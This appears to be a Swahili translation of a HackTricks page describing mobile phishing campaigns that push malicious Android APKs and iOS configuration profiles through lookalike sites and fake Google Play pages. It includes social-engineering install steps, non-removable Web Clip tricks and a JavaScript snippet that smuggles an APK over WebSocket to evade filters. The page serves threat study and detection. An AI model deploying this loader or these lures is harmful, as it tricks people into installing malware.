# <span class="translation-source-anchor" id="mobile-phishing--malicious-app-distribution-android--ios"></span>Ulaghai wa Simu za Mkononi na Usambazaji wa Programu Hasidi (Android na iOS)

{{#include ../../banners/hacktricks-training.md}}

> [!INFO]
> Ukurasa huu unaeleza mbinu zinazotumiwa na wahusika tishio kusambaza **APK hasidi za Android** na **wasifu wa usanidi wa vifaa vya mkononi vya iOS** kupitia ulaghai wa hadaa (SEO, uhandisi wa kijamii, maduka bandia, programu za uchumba, na kadhalika).
> Nyenzo hii imechukuliwa kutoka kampeni ya SarangTrap iliyofichuliwa na Zimperium zLabs (2025) na utafiti mwingine wa umma.<sup>[[1]](#references)</sup>

## <span class="translation-source-anchor" id="attack-flow"></span>Mtiririko wa Mashambulizi

1. **Miundombinu ya SEO/Hadaa**
   * Sajili makumi ya vikoa vinavyofanana na halisi (uchumba, hifadhi ya wingu, huduma za magari…).  
     – Tumia maneno muhimu ya lugha za eneo husika na emoji katika kipengele cha `<title>` ili kupanda kwenye viwango vya Google.  
     – Weka *zote mbili* , Android (`.apk`) na maagizo ya usakinishaji wa iOS, kwenye ukurasa mmoja wa kutua.
2. **Upakuaji wa Hatua ya Kwanza**
   * Android: kiungo cha moja kwa moja cha APK *isiyotiwa saini* au ya “duka la wahusika wengine”.  
   * iOS: kiungo cha `itms-services://` au HTTPS ya kawaida kinachoelekeza kwenye wasifu hasidi wa **mobileconfig** (tazama hapa chini).
3. **Tabia ya Android Baada ya Usakinishaji**
   * Utekelezaji unaodhibitiwa na C2, matumizi mabaya ya ruhusa, mbinu za kukwepa vizuizi vya dropper, ukusanyaji wa chinichini na tabia nyingine za programu hasidi baada ya usakinishaji zimeelezwa kwenye ukurasa maalum wa Unyonyaji wa Baada ya Kupenya wa Programu Hasidi za Android hapa chini.
4. **Mbinu ya Usambazaji wa iOS**
   * Wasifu mmoja wa **usanidi wa vifaa vya mkononi** unaweza kuomba `PayloadType=com.apple.sharedlicenses`, `com.apple.managedConfiguration` n.k. ili kusajili kifaa kwenye usimamizi unaofanana na “MDM”.  
   * Maagizo ya uhandisi wa kijamii:
     1. Fungua Mipangilio ➜ *Wasifu umepakuliwa*.
     2. Gusa *Sakinisha* mara tatu (picha za skrini ziko kwenye ukurasa wa hadaa).  
     3. Amini wasifu usiotia saini ➜ mshambuliaji hupata haki ya kufikia *Anwani* na *Picha* bila ukaguzi wa App Store.
5. **Mzigo wa Web Clip wa iOS (ikoni ya programu ya hadaa)**
   * Mizigo ya `com.apple.webClip.managed` inaweza **kubandika URL ya hadaa kwenye Skrini ya Mwanzo** ikiwa na ikoni/lebo yenye chapa.
   * Web Clip zinaweza kufanya kazi katika **skrini nzima** (huficha kiolesura cha kivinjari) na kuwekwa alama ya **kutoweza kuondolewa**, hivyo kumlazimisha mwathiriwa kufuta wasifu ili kuondoa ikoni.<sup>[[3]](#references)</sup>
6. **Tabaka la Mtandao**
   * HTTP ya kawaida, mara nyingi kwenye mlango wa 80 ikiwa na kichwa cha HOST kama vile `api.<phishingdomain>.com`.
   * `User-Agent: Dalvik/2.1.0 (Linux; U; Android 13; Pixel 6 Build/TQ3A.230805.001)` (hakuna TLS → ni rahisi kugundua).

## <span class="translation-source-anchor" id="android-malware-post-exploitation"></span>Programu hasidi za Android baada ya unyonyaji

Kwa mbinu za programu hasidi za Android baada ya usakinishaji, kama vile C2, matumizi mabaya ya Accessibility, viwekeleo, otomatiki ya ATS, upakiaji wa DEX kwa hatua, SMS za malipo ya juu na kuendelea kuwepo, tazama:

{{#ref}}
../basic-forensic-methodology/android-malware-post-exploitation.md
{{#endref}}

## <span class="translation-source-anchor" id="socketiowebsocket-based-apk-smuggling--fake-google-play-pages"></span>Ulaghai wa APK kwa kutumia Socket.IO/WebSocket + kurasa bandia za Google Play

Washambuliaji wanazidi kubadilisha viungo tuli vya APK na kutumia chaneli ya Socket.IO/WebSocket iliyopachikwa kwenye vishawishi vinavyoonekana kama Google Play. Hii huficha URL ya payload, hukwepa vichujio vya URL/viendelezi na kudumisha hali halisi ya usakinishaji.<sup>[[2]](#references)[[4]](#references)</sup>

Mtiririko wa kawaida wa mteja ulioonekana kwenye mashambulizi halisi:

<details>
<summary>Kipakua bandia cha Play kinachotumia Socket.IO (JavaScript)</summary>

```javascript
// Open Socket.IO channel and request payload
const socket = io("wss://<lure-domain>/ws", { transports: ["websocket"] });
socket.emit("startDownload", { app: "com.example.app" });

// Accumulate binary chunks and drive fake Play progress UI
const chunks = [];
socket.on("chunk", (chunk) => chunks.push(chunk));
socket.on("downloadProgress", (p) => updateProgressBar(p));

// Assemble APK client‑side and trigger browser save dialog
socket.on("downloadComplete", () => {
  const blob = new Blob(chunks, { type: "application/vnd.android.package-archive" });
  const url = URL.createObjectURL(blob);
  const a = document.createElement("a");
  a.href = url; a.download = "app.apk"; a.style.display = "none";
  document.body.appendChild(a); a.click();
});
```

</details>

Kwa nini hukwepa vidhibiti rahisi:
- Hakuna URL tuli ya APK inayowekwa wazi; payload huundwa upya kwenye kumbukumbu kutoka kwa fremu za WebSocket.
- Vichujio vya URL/MIME/viendelezi vinavyozuia majibu ya moja kwa moja ya .apk vinaweza kukosa data ya mfumo wa jozi inayopitishwa kupitia WebSockets/Socket.IO.
- Vitambazaji na mazingira ya majaribio ya URL ambayo hayatekelezi WebSockets havitapata payload.

Tazama pia mbinu na zana za WebSocket:

{{#ref}}
../../pentesting-web/websocket-attacks.md
{{#endref}}


## <span class="translation-source-anchor" id="references"></span>Marejeleo

- [1] [Kivuli cha Mapenzi: Kampeni ya Uporaji ya SarangTrap](https://zimperium.com/blog/the-dark-side-of-romance-sarangtrap-extortion-campaign)
- [2] [Socket.IO](https://socket.io)
- [3] [Mipangilio ya payload ya Web Clips kwa vifaa vya Apple](https://support.apple.com/guide/deployment/web-clips-payload-settings-depbc7c7808/web)
- [4] [Trojan ya Benki Inayolenga Watumiaji wa Android nchini Indonesia na Vietnam](https://dti.domaintools.com/banker-trojan-targeting-indonesian-and-vietnamese-android-users/)

{{#include ../../banners/hacktricks-training.md}}
